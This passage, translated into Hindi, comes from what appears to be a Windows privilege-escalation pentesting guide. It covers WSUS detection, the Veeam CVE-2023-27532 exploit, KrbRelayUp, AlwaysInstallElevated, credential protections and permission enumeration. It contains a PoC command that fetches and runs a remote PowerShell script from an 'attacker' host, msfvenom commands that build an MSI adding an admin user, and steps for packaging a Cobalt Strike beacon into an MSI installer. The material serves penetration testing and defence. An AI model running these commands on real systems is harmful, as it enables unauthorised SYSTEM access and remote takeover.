#### <span class="translation-source-anchor" id="detection-and-hardening-pivots"></span>पहचान और सुरक्षा-कठोरता के लिए जाँच-बिंदु

इस शृंखला के उपयोगी सर्वर-साइड और क्लाइंट-साइड जाँच-बिंदु हैं:<sup>[[39]](#references)</sup>

- `SUSDB` में `spCreateTargetGroup`, `spSetBatchURL` और `spDeployUpdate` के निष्पादन का ऑडिट करें; नए लक्ष्यीकरण समूहों, बाहरी सामग्री स्रोतों, `.txt`/`.esd` अपडेट पेलोड और अप्रत्याशित प्रिंसिपल (विशेषकर गैर-कंप्यूटर खातों) द्वारा किए गए डिप्लॉयमेंट की जाँच करें।
- `C:\Program Files\Update Services\LogFiles` में `ContentSyncAgent`, `FileVerified`, गलत वर्तनी वाले `FileVerficationFailed` और `EventId=364` की समीक्षा करें; सत्यापन को पेलोड एक्सटेंशन और सामग्री के मैजिक बाइट्स से मिलाएँ, न कि फ़ाइल के प्रत्यय पर भरोसा करें।
- ऐसे मामलों की तलाश करें जहाँ Windows Update इंस्टॉलेशन बार-बार विफल हो रहा हो/पुनःप्रयास कर रहा हो, और जहाँ `.txt` या `.esd` नाम वाली सामग्री से PE निष्पादन या अप्रत्याशित चाइल्ड-प्रोसेस/नेटवर्क गतिविधि हो।
- जहाँ समर्थित हो, डेटाबेस सेवा पर प्रमाणीकरण के लिए Extended Protection अनिवार्य करें और डेटाबेस तक नेटवर्क पहुँच को WSUS सर्वर तथा अधिकृत प्रशासनिक सिस्टम तक सीमित रखें। कस्टम-अपडेट प्रक्रियाओं पर `EXECUTE` अधिकार न्यूनतम करें और उनका ऑडिट करें।

## <span class="translation-source-anchor" id="third-party-auto-updaters-and-agent-ipc-local-privesc"></span>तृतीय-पक्ष ऑटो-अपडेटर और एजेंट IPC (स्थानीय विशेषाधिकार-वृद्धि)

कई एंटरप्राइज़ एजेंट localhost IPC सतह और विशेषाधिकार-युक्त अपडेट चैनल उपलब्ध कराते हैं। यदि नामांकन को हमलावर के सर्वर की ओर मोड़ा जा सकता है और अपडेटर किसी दुष्ट रूट CA या कमज़ोर हस्ताक्षरकर्ता-जाँच पर भरोसा करता है, तो स्थानीय उपयोगकर्ता दुर्भावनापूर्ण MSI पहुँचा सकता है, जिसे SYSTEM सेवा इंस्टॉल कर देती है। यहाँ एक सामान्यीकृत तकनीक देखें (Netskope stAgentSvc chain – CVE-2025-0309 पर आधारित):


{{#ref}}
abusing-auto-updaters-and-ipc.md
{{#endref}}

## <span class="translation-source-anchor" id="veeam-backup--replication-cve-2023-27532-system-via-tcp-9401"></span>Veeam Backup & Replication CVE-2023-27532 (TCP 9401 के ज़रिए SYSTEM)

मूल संस्करण-विशिष्ट विवरण और टोही नोट इस प्रकार थे:

Veeam B&R < `11.0.1.1261` में **TCP/9401** पर एक लोकलहोस्ट सेवा उपलब्ध है, जो हमलावर-नियंत्रित संदेशों को संसाधित करती है और **NT AUTHORITY\SYSTEM** के रूप में मनमाने आदेश चलाने देती है।<sup>[[12]](#references)</sup>

- **टोही**: लिस्नर और संस्करण की पुष्टि करें, जैसे `netstat -ano | findstr 9401` और `(Get-Item "C:\Program Files\Veeam\Backup and Replication\Backup\Veeam.Backup.Shell.exe").VersionInfo.FileVersion`।

Veeam Backup & Replication और Cloud Connect डिफ़ॉल्ट रूप से **TCP/9401 पर** एक मुख्य बैकअप सेवा का उपयोग करते हैं। [Veeam की सलाह](https://www.veeam.com/kb4424) बैकअप नेटवर्क परिधि के भीतर एन्क्रिप्ट किए गए कॉन्फ़िगरेशन-डेटाबेस क्रेडेंशियल्स के अनधिकृत खुलासे का वर्णन करती है; एक अलग सार्वजनिक PoC, **NT AUTHORITY\SYSTEM** के रूप में कमांड चलाने का तरीका दिखाता है।<sup>[[12]](#references)</sup> सेवा लोकलहोस्ट से परे किसी पते पर भी बाइंड हो सकती है, इसलिए उसका वास्तविक पता और PID जाँचें।

- **टोही**: पुष्टि करें कि TCP/9401 `Veeam.Backup.Service.exe` से संबंधित है, फिर इंस्टॉल किए गए उत्पाद और पैच मेटाडेटा की जाँच करें। `netstat -ano | findstr 9401` और `(Get-Item "C:\Program Files\Veeam\Backup and Replication\Backup\Veeam.Backup.Shell.exe").VersionInfo.FileVersion` सुराग हैं, पैच की पूरी जाँच नहीं।
- **न्यूनतम निश्चित संस्करण**: Veeam **11a build 11.0.1.1261 P20230227** और **12 build 12.0.0.1420 P20230223** को पहले निश्चित रिलीज़ के रूप में सूचीबद्ध करता है; इससे पहले की रिलीज़ प्रभावित हैं। केवल चार-भाग वाला फ़ाइल संस्करण यह नहीं बता सकता कि उसी बिल्ड नंबर पर कोई आधार बिल्ड बिना पैच का है या बाद के पैच वाला। सीमा वाले बिल्ड को निश्चित मानने से पहले पैच पहचानकर्ता को [विक्रेता के बिल्ड इतिहास](https://www.veeam.com/kb2680) से सत्यापित करें।
- **शोषण**: `VeeamHax.exe` जैसे PoC को आवश्यक Veeam DLLs के साथ उसी डायरेक्टरी में रखें, फिर लोकल सॉकेट पर SYSTEM पेलोड चलाएँ:

```powershell
.\VeeamHax.exe --cmd "powershell -ep bypass -c \"iex(iwr http://attacker/shell.ps1 -usebasicparsing)\""
```

सेवा कमांड को SYSTEM के रूप में चलाती है।

उद्धृत PoC, अतिरिक्त पूर्वापेक्षाएँ पूरी होने पर SYSTEM के रूप में कमांड चलाना दिखाता है; विक्रेता की सलाह क्रेडेंशियल-खुलासे की समस्या का वर्णन करती है।

## KrbRelayUp

मूल डिफ़ॉल्ट-परिवेश विवरण यह था:

Windows **डोमेन** परिवेशों में विशिष्ट परिस्थितियों के तहत **स्थानीय विशेषाधिकार-वृद्धि** की भेद्यता मौजूद होती है। इन परिस्थितियों में ऐसे परिवेश शामिल हैं जहाँ **LDAP signing लागू नहीं है,** उपयोगकर्ताओं के पास स्वयं-अधिकार हैं जिनसे वे **Resource-Based Constrained Delegation (RBCD)** कॉन्फ़िगर कर सकते हैं, और उपयोगकर्ता डोमेन में कंप्यूटर बना सकते हैं। ध्यान दें कि ये **आवश्यकताएँ** **डिफ़ॉल्ट सेटिंग्स** के तहत पूरी होती हैं।

स्थानीय Kerberos relay, कम विशेषाधिकार वाले लॉगऑन से अधिक विशेषाधिकार वाले डायरेक्टरी लेखन तक पहुँच सकता है, जब कोई उपयुक्त COM सर्वर प्रमाणीकरण करे और रिले किए गए प्रिंसिपल के पास लक्ष्य ऑब्जेक्ट पर अधिकार हों। [KrbRelay के दस्तावेज़](https://github.com/cube0x0/KrbRelay) RBCD और `msDS-KeyCredentialLink` (शैडो-क्रेडेंशियल) LDAP लेखन—दोनों का वर्णन करते हैं; KrbRelayUp इनमें से कुछ तरीकों को स्वचालित करता है। RBCD चेन के लिए लागू डेलिगेशन और लक्ष्य-ऑब्जेक्ट पर अधिकार आवश्यक हैं, जबकि शैडो-क्रेडेंशियल चेन के लिए की-क्रेडेंशियल लिखने के अधिकार और प्रमाणपत्र प्रमाणीकरण पथ का समर्थन करने वाला KDC आवश्यक है। इनमें से कोई भी तरीका केवल डोमेन सदस्यता से संभव नहीं होता।

वास्तविक DC की [LDAP signing](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-signing) और [LDAPS channel-binding](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-channel-binding) नीतियाँ जाँचें, रिले की गई पहचान का ऑब्जेक्ट ACL, और चुनी गई COM क्लास के प्रमाणीकरण तथा प्रतिरूपण स्तर जाँचें। कॉलर का लॉगऑन प्रकार और क्रेडेंशियल संदर्भ मायने रखते हैं: WinRM सत्र का व्यवहार इंटरैक्टिव लॉगऑन या नए क्रेडेंशियल वाले लॉगऑन से अलग हो सकता है। फ़ायरवॉल/OXID रूटिंग और इंस्टॉल किए गए अपडेट भी नतीजा बदल सकते हैं। अनुमति देने वाली नीति या मेल खाती ACL को समीक्षा के लिए संभावित मामला मानें; निष्क्रिय गणना से COM कोएर्शन, रिले प्रमाणीकरण या डायरेक्टरी में लेखन शुरू नहीं होना चाहिए। मशीन-अकाउंट शैडो क्रेडेंशियल से मशीन टिकट मिल सकता है और, केवल तभी जब उस अकाउंट के पास आवश्यक डायरेक्टरी प्रतिकृति अधिकार हों, DCSync का अलग रास्ता खुल सकता है।

**एक्सप्लॉइट खोजें** [**https://github.com/Dec0ne/KrbRelayUp**](https://github.com/Dec0ne/KrbRelayUp)

हमले के प्रवाह के बारे में अधिक जानकारी के लिए देखें [https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation/](https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation/)<sup>[[36]](#references)</sup>

## AlwaysInstallElevated

**यदि** ये 2 रजिस्टर **सक्षम** हैं (मान **0x1** है), तो किसी भी विशेषाधिकार वाले उपयोगकर्ता **इंस्टॉल** कर सकते हैं (निष्पादित) `*.msi` फ़ाइलों को NT AUTHORITY\\**SYSTEM** के रूप में।

```bash
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

### <span class="translation-source-anchor" id="metasploit-payloads"></span>Metasploit पेलोड

```bash
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi-nouac -o alwe.msi #No uac format
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi -o alwe.msi #Using the msiexec the uac won't be prompted
```

यदि आपके पास meterpreter सत्र है, तो आप **`exploit/windows/local/always_install_elevated`** मॉड्यूल का उपयोग करके इस तकनीक को स्वचालित कर सकते हैं।

### PowerUP

विशेषाधिकार बढ़ाने के लिए मौजूदा डायरेक्टरी में Windows MSI बाइनरी बनाने हेतु power-up का `Write-UserAddMSI` कमांड इस्तेमाल करें। यह स्क्रिप्ट पहले से संकलित MSI इंस्टॉलर बनाती है, जो उपयोगकर्ता/समूह जोड़ने का संकेत देता है (इसलिए आपको GIU एक्सेस की आवश्यकता होगी):

```
Write-UserAddMSI
```

विशेषाधिकार बढ़ाने के लिए बनाई गई बाइनरी को निष्पादित करें।

### MSI Wrapper

इस ट्यूटोरियल को पढ़ें और जानें कि इस टूल का उपयोग करके MSI रैपर कैसे बनाया जाता है। ध्यान दें कि यदि आप "**.bat**" फ़ाइल को रैपर में शामिल कर सकते हैं, अगर आप **सिर्फ़** **चलाना** चाहते हैं **कमांड लाइनें**


{{#ref}}
msi-wrapper.md
{{#endref}}

### <span class="translation-source-anchor" id="create-msi-with-wix"></span>WIX से MSI बनाएँ


{{#ref}}
create-msi-with-wix.md
{{#endref}}

### <span class="translation-source-anchor" id="create-msi-with-visual-studio"></span>Visual Studio से MSI बनाएँ

- Cobalt Strike या Metasploit से `C:\privesc\beacon.exe` में **एक नया Windows EXE TCP पेलोड** **जनरेट** करें
- **Visual Studio** खोलें, **नया प्रोजेक्ट बनाएँ** चुनें और खोज बॉक्स में "installer" टाइप करें। **Setup Wizard** प्रोजेक्ट चुनें और **Next** पर क्लिक करें।
- प्रोजेक्ट का नाम, जैसे **AlwaysPrivesc**, दें; स्थान के लिए **`C:\privesc`** इस्तेमाल करें; **समाधान और प्रोजेक्ट को एक ही डायरेक्टरी में रखें** चुनें और **Create** पर क्लिक करें।
- चरण 4 में से 3 (शामिल करने के लिए फ़ाइलें चुनें) तक पहुँचने तक **Next** पर क्लिक करते रहें। **Add** पर क्लिक करें और अभी जनरेट किया गया Beacon पेलोड चुनें। फिर **Finish** पर क्लिक करें।
- **Solution Explorer** में **AlwaysPrivesc** प्रोजेक्ट को हाइलाइट करें और **Properties** में, **TargetPlatform** को **x86** से बदलकर **x64** करें।
  - ऐसी अन्य प्रॉपर्टीज़ भी हैं जिन्हें आप बदल सकते हैं, जैसे **लेखक** और **निर्माता** , जिससे इंस्टॉल किया गया ऐप अधिक वैध दिख सकता है।
- प्रोजेक्ट पर राइट-क्लिक करें और **देखें > कस्टम ऐक्शन्स** चुनें।
- **इंस्टॉल** पर राइट-क्लिक करें और **कस्टम ऐक्शन जोड़ें** चुनें।
- **एप्लिकेशन फ़ोल्डर** पर डबल-क्लिक करें, अपनी **beacon.exe** फ़ाइल चुनें और **ठीक है** पर क्लिक करें। इससे यह सुनिश्चित होगा कि इंस्टॉलर चलाते ही beacon पेलोड निष्पादित हो जाए।
- **कस्टम ऐक्शन प्रॉपर्टीज़** के अंतर्गत, **Run64Bit** को **True** में बदलें।
- अंत में, **इसे बिल्ड करें**।
  - यदि चेतावनी `File 'beacon-tcp.exe' targeting 'x64' is not compatible with the project's target platform 'x86'` दिखाई देती है, तो सुनिश्चित करें कि आपने प्लेटफ़ॉर्म x64 पर सेट किया है।

### <span class="translation-source-anchor" id="msi-installation"></span>MSI इंस्टॉलेशन

दुर्भावनापूर्ण `.msi` फ़ाइल का **इंस्टॉलेशन** **पृष्ठभूमि में:** निष्पादित करने के लिए

```
msiexec /quiet /qn /i C:\Users\Steve.INFERNO\Downloads\alwe.msi
```

इस भेद्यता का फायदा उठाने के लिए आप यह इस्तेमाल कर सकते हैं: _exploit/windows/local/always_install_elevated_

## <span class="translation-source-anchor" id="antivirus-and-detectors"></span>एंटीवायरस और डिटेक्टर

### <span class="translation-source-anchor" id="audit-settings"></span>ऑडिट सेटिंग्स

ये सेटिंग्स तय करती हैं कि क्या **लॉग** किया जा रहा है, इसलिए आपको इन पर ध्यान देना चाहिए

```
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System\Audit
```

### WEF

Windows Event Forwarding के बारे में यह जानना उपयोगी है कि लॉग कहाँ भेजे जाते हैं

```bash
reg query HKLM\Software\Policies\Microsoft\Windows\EventLog\EventForwarding\SubscriptionManager
```

### LAPS

**LAPS** को **स्थानीय Administrator पासवर्ड के प्रबंधन** के लिए डिज़ाइन किया गया है, ताकि डोमेन से जुड़े कंप्यूटरों पर हर पासवर्ड **अद्वितीय, यादृच्छिक और नियमित रूप से अपडेट किया गया** हो। ये पासवर्ड Active Directory में सुरक्षित रूप से संग्रहीत होते हैं और केवल वे उपयोगकर्ता ही इन्हें ऐक्सेस कर सकते हैं जिन्हें ACL के माध्यम से पर्याप्त अनुमतियाँ दी गई हों। इससे वे अधिकृत होने पर स्थानीय एडमिन पासवर्ड देख सकते हैं।


{{#ref}}
../active-directory-methodology/laps.md
{{#endref}}

### WDigest

यदि सक्रिय हो, तो **साधारण-पाठ वाले पासवर्ड LSASS** (Local Security Authority Subsystem Service) में संग्रहीत होते हैं।\
[**इस पृष्ठ पर WDigest के बारे में अधिक जानकारी**](../stealing-credentials/credentials-protections.md#wdigest)।

```bash
reg query 'HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest' /v UseLogonCredential
```

### <span class="translation-source-anchor" id="lsa-protection"></span>LSA सुरक्षा

**Windows 8.1** से शुरू करके, Microsoft ने Local Security Authority (LSA) के लिए बेहतर सुरक्षा पेश की, ताकि अविश्वसनीय प्रक्रियाओं द्वारा इसकी **मेमोरी पढ़ने** या कोड इंजेक्ट करने के प्रयासों को **रोका** जा सके और सिस्टम को अधिक सुरक्षित बनाया जा सके।\
[**यहाँ LSA Protection के बारे में अधिक जानकारी**](../stealing-credentials/credentials-protections.md#lsa-protection)।

```bash
reg query 'HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\LSA' /v RunAsPPL
```

### <span class="translation-source-anchor" id="credentials-guard"></span>क्रेडेंशियल्स गार्ड

**Credential Guard** को **Windows 10** में पेश किया गया था। इसका उद्देश्य किसी डिवाइस पर संग्रहीत क्रेडेंशियल्स को पास-द-हैश हमलों जैसे खतरों से सुरक्षित रखना है। [**Credential Guard के बारे में अधिक जानकारी यहाँ उपलब्ध है।**](../stealing-credentials/credentials-protections.md#credential-guard)

```bash
reg query 'HKLM\System\CurrentControlSet\Control\LSA' /v LsaCfgFlags
```

### <span class="translation-source-anchor" id="cached-credentials"></span>कैश किए गए क्रेडेंशियल्स

**डोमेन क्रेडेंशियल्स** का प्रमाणीकरण **Local Security Authority** (LSA) द्वारा किया जाता है और ऑपरेटिंग सिस्टम के घटक उनका उपयोग करते हैं। जब किसी उपयोगकर्ता के लॉगऑन डेटा का प्रमाणीकरण किसी पंजीकृत सुरक्षा पैकेज द्वारा किया जाता है, तो आम तौर पर उस उपयोगकर्ता के लिए डोमेन क्रेडेंशियल्स स्थापित किए जाते हैं।\
[**कैश किए गए क्रेडेंशियल्स के बारे में अधिक जानकारी यहाँ**](../stealing-credentials/credentials-protections.md#cached-credentials)।

```bash
reg query "HKEY_LOCAL_MACHINE\SOFTWARE\MICROSOFT\WINDOWS NT\CURRENTVERSION\WINLOGON" /v CACHEDLOGONSCOUNT
```

## <span class="translation-source-anchor" id="users--groups"></span>उपयोगकर्ता और समूह

### <span class="translation-source-anchor" id="enumerate-users--groups"></span>उपयोगकर्ताओं और समूहों की सूची बनाएँ

जाँचें कि जिन समूहों के आप सदस्य हैं, उनमें से किसी के पास उपयोगी अनुमतियाँ तो नहीं हैं

```bash
# CMD
net users %username% #Me
net users #All local users
net localgroup #Groups
net localgroup Administrators #Who is inside Administrators group
whoami /all #Check the privileges

# PS
Get-WmiObject -Class Win32_UserAccount
Get-LocalUser | ft Name,Enabled,LastLogon
Get-ChildItem C:\Users -Force | select Name
Get-LocalGroupMember Administrators | ft Name, PrincipalSource
```

### <span class="translation-source-anchor" id="privileged-groups"></span>विशेषाधिकार प्राप्त समूह

यदि आप **किसी विशेषाधिकार प्राप्त समूह के सदस्य हैं, तो आप विशेषाधिकार बढ़ा सकते हैं**। विशेषाधिकार प्राप्त समूहों और विशेषाधिकार बढ़ाने के लिए उनका दुरुपयोग करने के तरीकों के बारे में यहाँ जानें:


{{#ref}}
../active-directory-methodology/privileged-groups-and-token-privileges.md
{{#endref}}

### <span class="translation-source-anchor" id="token-manipulation"></span>टोकन में हेरफेर

**और जानें** कि इस पेज पर **टोकन** क्या है: [**Windows Tokens**](../authentication-credentials-uac-and-efs/index.html#access-tokens)।\
**रोचक टोकनों के बारे में जानने** और उनका दुरुपयोग कैसे किया जाता है, यह जानने के लिए यह पृष्ठ देखें:


{{#ref}}
privilege-escalation-abusing-tokens.md
{{#endref}}

### <span class="translation-source-anchor" id="logged-users--sessions"></span>लॉग इन किए हुए उपयोगकर्ता / सत्र

```bash
qwinsta
klist sessions
```

### <span class="translation-source-anchor" id="home-folders"></span>होम फ़ोल्डर

```bash
dir C:\Users
Get-ChildItem C:\Users
```

### <span class="translation-source-anchor" id="password-policy"></span>पासवर्ड नीति

```bash
net accounts
```

### <span class="translation-source-anchor" id="get-the-content-of-the-clipboard"></span>क्लिपबोर्ड की सामग्री प्राप्त करें

```bash
powershell -command "Get-Clipboard"
```

## <span class="translation-source-anchor" id="running-processes"></span>चल रही प्रक्रियाएँ

### <span class="translation-source-anchor" id="file-and-folder-permissions"></span>फ़ाइल और फ़ोल्डर की अनुमतियाँ

सबसे पहले, प्रक्रियाओं की सूची बनाते समय **प्रक्रिया की कमांड लाइन में पासवर्ड खोजें**।\
जाँचें कि क्या आप **चल रही किसी बाइनरी को ओवरराइट कर सकते हैं** , या क्या आपको बाइनरी फ़ोल्डर में लिखने की अनुमति है, ताकि संभावित [**DLL Hijacking हमलों**](dll-hijacking/index.html) का लाभ उठाया जा सके:

```bash
Tasklist /SVC #List processes running and services
tasklist /v /fi "username eq system" #Filter "system" processes

#With allowed Usernames
Get-WmiObject -Query "Select * from Win32_Process" | where {$_.Name -notlike "svchost*"} | Select Name, Handle, @{Label="Owner";Expression={$_.GetOwner().User}} | ft -AutoSize

#Without usernames
Get-Process | where {$_.ProcessName -notlike "svchost*"} | ft ProcessName, Id
```

हमेशा जाँचें कि कोई [**electron/cef/chromium डिबगर** चल तो नहीं रहा; विशेषाधिकार बढ़ाने के लिए आप उसका दुरुपयोग कर सकते हैं](../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md)।

डिबगर का लिसनर थोड़े समय के लिए सक्रिय हो सकता है, इसलिए पोर्ट की किसी एक निष्क्रिय स्नैपशॉट में उसका न दिखना यह साबित नहीं करता कि वह कभी उजागर नहीं हुआ। देखे गए किसी भी लिसनर का उसके PID, प्रक्रिया के स्वामी और उस तक पहुँचने की कम विशेषाधिकार वाले उपयोगकर्ता की क्षमता से मिलान करें; केवल एप्लिकेशन का नाम या डिबग फ़्लैग यह साबित नहीं करता कि उपयोगकर्ताओं के बीच कोड निष्पादन संभव है। नियमित गणना निष्क्रिय तरीके से करें, डीबगर कमांड न भेजें।

**प्रक्रियाओं की बाइनरी फ़ाइलों की अनुमतियाँ जाँचना**

```bash
for /f "tokens=2 delims='='" %%x in ('wmic process list full^|find /i "executablepath"^|find /i /v "system32"^|find ":"') do (
	for /f eol^=^"^ delims^=^" %%z in ('echo %%x') do (
		icacls "%%z"
2>nul | findstr /i "(F) (M) (W) :\\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo.
	)
)
```

**प्रक्रियाओं की बाइनरी फ़ाइलों वाले फ़ोल्डरों की अनुमतियों की जाँच करना (**[**DLL Hijacking**](dll-hijacking/index.html))

```bash
for /f "tokens=2 delims='='" %%x in ('wmic process list full^|find /i "executablepath"^|find /i /v
"system32"^|find ":"') do for /f eol^=^"^ delims^=^" %%y in ('echo %%x') do (
	icacls "%%~dpy\" 2>nul | findstr /i "(F) (M) (W) :\\" | findstr /i ":\\ everyone authenticated users
todos %username%" && echo.
)
```

### <span class="translation-source-anchor" id="snort-dynamic-preprocessor-directories"></span>Snort डायनेमिक प्रीप्रोसेसर निर्देशिकाएँ

Snort 2, `dynamicpreprocessor directory` में से साझा लाइब्रेरी लोड कर सकता है, जिसे `snort.exe -c <config>` से चुने गए कॉन्फ़िगरेशन में घोषित किया गया हो। किसी शेड्यूल किए गए कार्य या सेवा के लिए, जो Snort को किसी दूसरे खाते के अंतर्गत चलाती है, उस सटीक कॉन्फ़िगरेशन और घोषित मॉड्यूल निर्देशिका की ACL जाँचें। यदि आपका टोकन वहाँ फ़ाइलें बना सकता है, तो अगली बार उस कार्य या सेवा द्वारा मॉड्यूल लोड किए जाने पर कोड निष्पादन की समीक्षा के लिए यह पथ उम्मीदवार है। रन-ऐज़ खाते के प्रभावी विशेषाधिकारों, सक्रिय कॉन्फ़िगरेशन, मॉड्यूल अनुकूलता और किसी भी डिनाय या शेयर प्रतिबंध की पुष्टि करें; केवल लिखने योग्य निर्देशिका होने से विशेषाधिकार वृद्धि साबित नहीं होती। [Snort के डायनेमिक प्रीप्रोसेसर का दस्तावेज़](https://www.snort.org/documents/dpx-readme) रनटाइम मॉड्यूल लोडिंग का वर्णन करता है।

### <span class="translation-source-anchor" id="privileged-web-service-with-a-writable-document-root"></span>लिखने योग्य दस्तावेज़ रूट वाली विशेषाधिकार-प्राप्त वेब सेवा

Windows Apache इंस्टॉलेशन पर, सेवा के निष्पादन पथ और रन-ऐज़ खाते की तुलना उसके सक्रिय `httpd.conf` में दिए गए `DocumentRoot` से करें। सामान्य XAMPP लेआउट के लिए, `C:\xampp\apache\conf\httpd.conf` और उसके कॉन्फ़िगर किए गए दस्तावेज़ रूट की ACL जाँचें, जो अक्सर `C:\xampp\htdocs` होता है। यदि कम विशेषाधिकार वाला उपयोगकर्ता उस रूट में फ़ाइलें बना सकता है, जबकि Apache `LocalSystem` के रूप में चलता है, तो सर्वर-साइड कोड निष्पादन होस्ट की विशेषाधिकार सीमा पार कर सकता है। पुष्टि करें कि सेवा चल रही है, सटीक पथ सर्व किया जा रहा है और सर्वर-साइड हैंडलर फ़ाइल प्रकार को संसाधित करता है; केवल लिखने योग्य रूट फ़ाइल बनाने की क्षमता साबित करता है। कोई जाँच-फ़ाइल लिखे बिना ACL देखें:

```powershell
Get-CimInstance Win32_Service -Filter "Name='Apache2.4'" | Select-Object Name, State, StartName, PathName
Select-String -Path 'C:\xampp\apache\conf\httpd.conf' -Pattern '^\s*DocumentRoot\s+'
icacls 'C:\xampp\htdocs'
```

सामान्य WAMP इंस्टॉलेशन में, सेवा किसी संस्करण-युक्त `C:\wamp64\bin\apache\apache*\bin\httpd.exe` (या 32-बिट लेआउट के लिए `C:\wamp\...`) की ओर संकेत कर सकती है; कॉन्फ़िगरेशन उसके पास `conf\httpd.conf` में और डिफ़ॉल्ट रूट `C:\wamp64\www` या `C:\wamp\www` में हो सकता है। सटीक सेवा इमेज, उसकी रन-ऐज़ पहचान, प्रभावी `DocumentRoot` (जिसमें `${INSTALL_DIR}` का विस्तार और वर्चुअल-होस्ट ओवरराइड शामिल हैं) तथा रूट ACL—इन सभी की एक साथ जाँच करें। लिखने योग्य WAMP निर्देशिका से यह साबित नहीं होता कि Apache `SYSTEM` के रूप में चलता है या सबमिट की गई फ़ाइल निष्पादित करता है। [Apache बताता है कि Windows सेवा अपना कॉन्फ़िगरेशन कैसे चुनती है](https://httpd.apache.org/docs/2.4/platform/windows.html#winnt-service)।

### <span class="translation-source-anchor" id="writable-iis-root-and-application-pool-network-identity"></span>लिखने योग्य IIS रूट और एप्लिकेशन पूल की नेटवर्क पहचान

IIS में, किसी लिखने योग्य भौतिक निर्देशिका को `applicationHost.config` में किसी **सक्रिय साइट/एप्लिकेशन** से मैप करें, फिर उसके कॉन्फ़िगर किए गए पूल और सर्वर-साइड हैंडलर की पहचान करें। सर्व की गई निर्देशिका में रखे गए कोड कोड-पूल के रूप में तभी चलता है, जब IIS उस फ़ाइल प्रकार को संसाधित करे और उस मार्ग तक पहुँचा जा सके। लिखने योग्य निर्देशिका को कोड निष्पादन मानने से पहले, मौजूदा उपयोगकर्ता की प्रभावी फ़ाइल-बनाने की पहुँच, साइट की रनटाइम स्थिति, हैंडलर और प्रति-पथ ओवरराइड जाँचें।

ASP.NET डायनेमिक कंपाइलेशन समीक्षा के लिए एक अलग पथ प्रस्तुत करता है: एप्लिकेशन की कंपाइलेशन निर्देशिका में बनाई गई फ़ाइलें। डिफ़ॉल्ट रूप से, संबंधित .NET Framework इंस्टॉलेशन के नीचे `Temporary ASP.NET Files` निर्देशिका होती है, लेकिन एप्लिकेशन का `<compilation tempDirectory>` इसे बदल सकता है। [Microsoft इस स्थान और प्रति-एप्लिकेशन उपनिर्देशिकाओं का दस्तावेज़ देता है](https://learn.microsoft.com/en-us/previous-versions/aspnet/ms366723%28v%3Dvs.100%29) और [सुझाव देता है कि जब एप्लिकेशन पूल एक-दूसरे पर भरोसा न करते हों, तो कंपाइलेशन निर्देशिकाओं को अलग रखा जाए](https://learn.microsoft.com/en-us/iis/manage/creating-websites/provisioning-iis-7-sites-for-shared-hosting#configuring-aspnet-temporary-compilation-directories)। यदि कम विशेषाधिकार वाला टोकन **विशिष्ट** एप्लिकेशन के कैश में जनरेट किए गए स्रोत को बदल सकता है, तो निर्धारित करें कि क्या वह एप्लिकेशन उसे अधिक विशेषाधिकार वाली [वर्कर-प्रोसेस पहचान](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities) के अंतर्गत फिर से कंपाइल करता है। केवल किसी फ़ाइल या डायरेक्टरी का ACL कोड निष्पादन सिद्ध नहीं करता: कैश का मिलान सक्रिय एप्लिकेशन, प्रभावी टोकन और ACL, कंपाइलेशन सेटिंग, प्रोसेस पहचान और किसी भी री-कंपाइलेशन के समय से करें। केवल-पठन मेटाडेटा समीक्षा का उपयोग करें; गणना के दौरान कंपाइलेशन ट्रिगर न करें और न ही कैश फ़ाइलें बदलें।

`ApplicationPoolIdentity` या `NetworkService` के रूप में कॉन्फ़िगर किया गया IIS पूल आमतौर पर डोमेन संसाधनों के साथ **होस्ट कंप्यूटर खाते** के रूप में प्रमाणीकरण करता है, भले ही उसका स्थानीय टोकन कम विशेषाधिकार वाला हो। `LocalSystem` को स्थानीय स्तर पर पहले से ही उच्च विशेषाधिकार प्राप्त हैं और यह नेटवर्क पर कंप्यूटर खाते का भी उपयोग करता है; `LocalService` आम तौर पर अनाम नेटवर्क क्रेडेंशियल प्रस्तुत करता है। इसके बजाय, `SpecificUser` पूल अपने कॉन्फ़िगर किए गए खाते का उपयोग करता है। [Microsoft इन पहचान प्रकारों का दस्तावेज़ीकरण करता है](https://learn.microsoft.com/en-us/iis/configuration/system.applicationhost/applicationpools/add/processmodel) और [एप्लिकेशन-पूल की नेटवर्क पहचान](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities) का भी। छोड़ी गई पहचान सेटिंग में पूल के डिफ़ॉल्ट मान विरासत में मिल सकते हैं, जो IIS के अलग-अलग संस्करणों में भिन्न होते हैं; इसलिए पूल के नाम से अनुमान लगाने के बजाय प्रभावी कॉन्फ़िगरेशन निर्धारित करें। यदि कोड निष्पादन कंप्यूटर-खाता नेटवर्क पहचान वाले पूल तक पहुँचता है, तो उस **विशिष्ट कंप्यूटर** के डायरेक्टरी अधिकारों का आकलन करें। [DCSync](../active-directory-methodology/dcsync.md) के लिए डोमेन नामकरण संदर्भ पर प्रतिकृति अधिकार आवश्यक हैं; केवल मशीन-खाता टिकट या होस्ट की भूमिका से ये अधिकार सिद्ध नहीं होते। निष्क्रिय गणना में फ़ाइल अपलोड किए बिना, नेटवर्क प्रमाणीकरण किए बिना या टिकट माँगे बिना कॉन्फ़िगरेशन और ACL की जाँच करनी चाहिए।

